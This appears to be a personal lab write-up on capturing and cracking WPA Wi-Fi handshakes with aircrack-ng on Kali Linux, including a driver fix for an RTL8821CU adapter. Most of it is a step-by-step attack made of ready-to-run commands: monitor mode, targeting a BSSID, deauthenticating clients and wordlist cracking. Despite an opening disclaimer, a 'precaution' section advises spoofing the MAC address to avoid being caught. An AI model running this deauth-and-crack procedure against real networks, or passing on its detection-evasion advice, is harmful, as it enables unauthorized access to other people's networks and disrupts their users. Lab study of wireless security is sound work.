# WPA Handshake Capture - Ethical Hacking Lab
> ⚠️ WARNING: This is for EDUCATIONAL purposes only.
> Test ONLY on your own network or a lab network you own.
> Unauthorized access to others' networks is illegal under
> the IT Act 2000, India.

## My Setup
- OS: Kali Linux 2026.1 (VirtualBox on Windows 11)
- Adapter: RTL8821CU USB WiFi
- Tools: aircrack-ng suite

## Problem I Faced
- aireplay-ng --test showed "Found 0 APs"
- Deauth not working — "No such BSSID available"
- Root cause: RTL8821CU default driver has NO injection support
## precaution
- make sure change you MAC address for hide your identity to  being caught
- Bring interface down first
```bash
ip link set eth0 down
```
-use the following command based on the purpose wheather you need random address or manual address
```bash
macchanger -r eth0 
```
```bash
macchanger -m XX:XX:XX:XX:XX:XX eth0
```
-note use XX:XX:XX: instead your own addressing 

## Check For USB in Virtual Box
- Use the Following command to find wheather the Usb device identifed by the Virutalbox
```bash
lsusb
```
- Check the Name of The Usb if appeares Good to go
- Note
> if not appear it can't be identified by your virtualbox so . click the device on top of the virtual box and then select the usb from the menu appeared and then click your usb dongle or adapter that connected in the pc
- verify by the same command

## Run Before any Installation
- Full System update and upgrade
  ```bash
  sudo apt update && sudo apt full-upgrade -y
  ```
 
## Fix — Install Patched Driver
```bash
sudo apt install -y dkms git build-essential linux-headers-$(uname -r)
git clone https://github.com/morrownr/8821cu-20210916.git
cd 8821cu-20210916
sudo ./install-driver.sh
reboot
```
-Note
> while running the command of ./install-driver.sh in some system may throw error like "bc" not found or missing packet . follow the instruction apeared after error to make sure you have smooth flow
>after successfull installsation it ask for configuration click N and then ask for immedate reboot click yes 

## Full Step-by-Step Procedure

### Step 1 — Kill NetworkManager interference
```bash
sudo airmon-ng check kill
```

### Step 2 — Enable monitor mode
```bash
sudo ip link set wlan0 down
sudo iw dev wlan0 set type monitor
sudo ip link set wlan0 up
```
- Alternate Which one Works for your chip by check the next step command
```bash
sudo airmon-ng start wlan0
```
- Note
> wlan0 is a interface it changes so based on the name in your terminal change accordingly and in some adpator show wlan0mon use accordingly

### Step 3 — Verify injection works
```bash
sudo aireplay-ng --test wlan0mon
# Must show APs found — if 0 APs, driver is broken
```

### Step 4 — Scan for your target network
```bash
sudo airodump-ng wlan0
# Note the BSSID (router MAC) and CH (channel) of your network
```

### Step 5 — Lock on to target and capture
```bash
sudo airodump-ng -c [channel] --bssid [BSSID] -w capture wlan0mon
```

### Step 6 — Deauth in second terminal
```bash
sudo aireplay-ng --deauth 10 -a [BSSID] wlan0mon
# Wait for "WPA handshake: XX:XX:XX:XX:XX:XX" in airodump
```

### Step 7 — Crack with wordlist
```bash
aircrack-ng capture.cap -w /usr/share/wordlists/rockyou.txt
```

## What I Learned
- Monitor mode ≠ Injection support (two separate capabilities)
- RTL8821CU needs community patched driver from morrownr
- VirtualBox USB passthrough causes random injection failures
- Always run --test before attempting deauth
- Kill wpa_supplicant and NetworkManager before starting

## References
- https://github.com/morrownr/8821cu-20210916
